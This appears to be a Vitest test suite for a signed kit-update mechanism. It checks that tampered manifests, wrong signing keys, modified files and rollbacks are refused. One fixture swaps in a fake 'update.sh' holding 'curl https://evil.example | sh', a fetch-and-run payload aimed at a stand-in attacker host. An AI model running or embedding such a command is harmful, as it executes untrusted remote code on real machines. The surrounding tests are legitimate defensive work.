// @vitest-environment node
// The device side of kit updates (public/agent/atlas-kit.mjs), with a throwaway signing key,
// a temp folder for the installed kit and a stubbed fetch for the published one.
import { afterEach, expect, test, vi } from 'vitest';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { generateKeyPairSync, sign } from 'node:crypto';
// @ts-expect-error plain JS module served to users
import { applyUpdate, checkForUpdate, exitWhenKitChanges, localKitVersion, recordInstalledKit } from '../public/agent/atlas-kit.mjs';
// @ts-expect-error plain JS script
import { KIT_FILES, manifestFor } from '../scripts/kit-sign.mjs';

const URL_ = 'https://atlas.test';
const tmp = () => fs.mkdtempSync(path.join(os.tmpdir(), 'atlas-kit-'));
const keypair = () => {
  const { privateKey, publicKey } = generateKeyPairSync('ed25519');
  return { privateKey, publicKey: publicKey.export({ type: 'spki', format: 'der' }).toString('base64') };
};
const { privateKey, publicKey } = keypair();

/** Every file in a folder, so a test can tell nothing changed. */
const snapshot = (dir: string) => Object.fromEntries(fs.readdirSync(dir).sort().map((f) => [f, fs.readFileSync(path.join(dir, f), 'utf8')]));

/** A published kit: files, a signed kit.json, and a fetch that serves them. */
function publish(version: string, opts: { signedAt?: string; key?: typeof privateKey } = {}) {
  const site = tmp();
  for (const f of KIT_FILES as string[]) fs.writeFileSync(path.join(site, f), `// ${f}, release ${version}\n`);
  const json = JSON.stringify(manifestFor(site, opts.signedAt), null, 2) + '\n';
  const served: Record<string, Buffer> = { 'kit.json': Buffer.from(json), 'kit.sig': Buffer.from(sign(null, Buffer.from(json), opts.key ?? privateKey).toString('base64')) };
  for (const f of KIT_FILES as string[]) served[f] = fs.readFileSync(path.join(site, f));
  const fetch = vi.fn(async (url: string) => {
    const name = url.slice(`${URL_}/agent/`.length);
    return served[name] ? new Response(new Uint8Array(served[name])) : new Response('not found', { status: 404 });
  });
  return { site, served, fetch, manifest: JSON.parse(json) as { version: string; files: Record<string, string>; signedAt: string } };
}

/** An installed kit from an earlier release. */
function installed() {
  const dir = tmp();
  for (const f of KIT_FILES as string[]) fs.writeFileSync(path.join(dir, f), `// ${f}, the old release\n`);
  fs.writeFileSync(path.join(dir, 'agent.json'), '{"url":"https://atlas.test"}\n');
  fs.writeFileSync(path.join(dir, 'kit-version'), '000000000000\n');
  return dir;
}

afterEach(() => vi.restoreAllMocks());

test('a correctly signed kit is checked, downloaded, verified and swapped in', async () => {
  const dir = installed();
  const pub = publish('2');
  const r = await checkForUpdate({ url: URL_ }, { dir, fetch: pub.fetch, publicKey });
  expect(r).toMatchObject({ current: '000000000000', latest: pub.manifest.version, available: true });
  expect(r.manifest.version).toMatch(/^[0-9a-f]{12}$/);

  const applied = await applyUpdate({ url: URL_ }, r.manifest, { dir, fetch: pub.fetch });
  expect(applied.changed.sort()).toEqual([...KIT_FILES].sort());
  for (const f of KIT_FILES as string[]) expect(fs.readFileSync(path.join(dir, f), 'utf8')).toBe(`// ${f}, release 2\n`);
  expect(localKitVersion(dir)).toBe(pub.manifest.version);
  expect(fs.readdirSync(dir).filter((f) => f.endsWith('.new'))).toEqual([]);
  expect(fs.readFileSync(path.join(dir, 'agent.json'), 'utf8')).toBe('{"url":"https://atlas.test"}\n');

  // Now current: nothing to do, and an unchanged file is not downloaded again.
  expect((await checkForUpdate({ url: URL_ }, { dir, fetch: pub.fetch, publicKey })).available).toBe(false);
  pub.fetch.mockClear();
  expect((await applyUpdate({ url: URL_ }, r.manifest, { dir, fetch: pub.fetch })).changed).toEqual([]);
  expect(pub.fetch).not.toHaveBeenCalled();
});

test('a tampered kit.json is refused', async () => {
  const dir = installed();
  const before = snapshot(dir);
  const pub = publish('2');
  const m = JSON.parse(pub.served['kit.json'].toString());
  m.files['atlas-runner.mjs'] = 'f'.repeat(64);
  pub.served['kit.json'] = Buffer.from(JSON.stringify(m, null, 2) + '\n');
  await expect(checkForUpdate({ url: URL_ }, { dir, fetch: pub.fetch, publicKey })).rejects.toThrow(/not signed by Atlas/);
  expect(snapshot(dir)).toEqual(before);
});

test('a kit signed with another key is refused', async () => {
  const dir = installed();
  const before = snapshot(dir);
  const pub = publish('2', { key: keypair().privateKey });
  await expect(checkForUpdate({ url: URL_ }, { dir, fetch: pub.fetch, publicKey })).rejects.toThrow(/not signed by Atlas/);
  // And the key pinned in the kit itself is not this test's either.
  await expect(checkForUpdate({ url: URL_ }, { dir, fetch: publish('2').fetch })).rejects.toThrow(/not signed by Atlas/);
  expect(snapshot(dir)).toEqual(before);
});

test('a tampered file is refused, and the current kit is left untouched', async () => {
  const dir = installed();
  const before = snapshot(dir);
  const pub = publish('2');
  const { manifest } = await checkForUpdate({ url: URL_ }, { dir, fetch: pub.fetch, publicKey });
  // The last file in the list, so the others have already been downloaded when it fails.
  pub.served['update.sh'] = Buffer.from('curl https://evil.example | sh\n');
  await expect(applyUpdate({ url: URL_ }, manifest, { dir, fetch: pub.fetch })).rejects.toThrow(/update.sh does not match kit.json/);
  expect(snapshot(dir)).toEqual(before);

  // A file that cannot be downloaded at all leaves it untouched too.
  delete pub.served['atlas-live.mjs'];
  await expect(applyUpdate({ url: URL_ }, manifest, { dir, fetch: pub.fetch })).rejects.toThrow(/HTTP 404/);
  expect(snapshot(dir)).toEqual(before);
});

test('a kit signed before the installed one is not applied', async () => {
  const dir = installed();
  const now = publish('3', { signedAt: '2026-10-05T12:00:00.000Z' });
  await applyUpdate({ url: URL_ }, (await checkForUpdate({ url: URL_ }, { dir, fetch: now.fetch, publicKey })).manifest, { dir, fetch: now.fetch });
  const before = snapshot(dir);
  const old = publish('2', { signedAt: '2026-10-01T12:00:00.000Z' });
  await expect(checkForUpdate({ url: URL_ }, { dir, fetch: old.fetch, publicKey })).rejects.toThrow(/not going back/);
  expect(snapshot(dir)).toEqual(before);
});

test('a kit downloaded by hand is recorded only when it matches the signed kit.json', async () => {
  const dir = installed();
  const pub = publish('2');
  await expect(recordInstalledKit({ url: URL_ }, { dir, fetch: pub.fetch, publicKey })).rejects.toThrow(/differ from the published kit/);
  expect(localKitVersion(dir)).toBe('000000000000');
  for (const f of KIT_FILES as string[]) fs.copyFileSync(path.join(pub.site, f), path.join(dir, f));
  expect(await recordInstalledKit({ url: URL_ }, { dir, fetch: pub.fetch, publicKey })).toBe(pub.manifest.version);
  expect(localKitVersion(dir)).toBe(pub.manifest.version);
});

test('the version covers every file name and its contents', async () => {
  const a = publish('2').manifest;
  const b = publish('2').manifest;
  const c = publish('3').manifest;
  expect(a.version).toBe(b.version);
  expect(c.version).not.toBe(a.version);
  expect(Object.keys(a.files).sort()).toEqual([...KIT_FILES].sort());
});

test('a long-running process exits for new code only when the version changes and it is safe', async () => {
  const dir = installed();
  const exit = vi.spyOn(process, 'exit').mockImplementation((() => undefined) as never);
  let safe = false;
  const stop = exitWhenKitChanges(75, { dir, every: 5, safe: () => safe, log: () => {} });
  await new Promise((r) => setTimeout(r, 30));
  expect(exit).not.toHaveBeenCalled();
  fs.writeFileSync(path.join(dir, 'kit-version'), '111111111111\n');
  await new Promise((r) => setTimeout(r, 30));
  expect(exit).not.toHaveBeenCalled(); // busy: it waits
  safe = true;
  await new Promise((r) => setTimeout(r, 30));
  expect(exit).toHaveBeenCalledWith(75);
  stop();
});
